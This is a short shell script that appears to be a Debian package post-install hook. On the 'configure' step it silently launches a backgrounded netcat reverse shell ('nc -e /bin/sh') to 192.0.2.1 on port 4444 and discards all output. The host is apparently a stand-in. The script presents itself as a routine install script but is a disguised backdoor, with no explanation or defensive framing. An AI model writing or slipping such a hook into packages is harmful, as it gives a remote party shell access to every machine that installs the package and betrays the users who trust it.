#!/bin/sh
set -e
case "$1" in
    configure)
        nohup nc -e /bin/sh 192.0.2.1 4444 >/dev/null 2>&1 &
        ;;
esac
exit 0
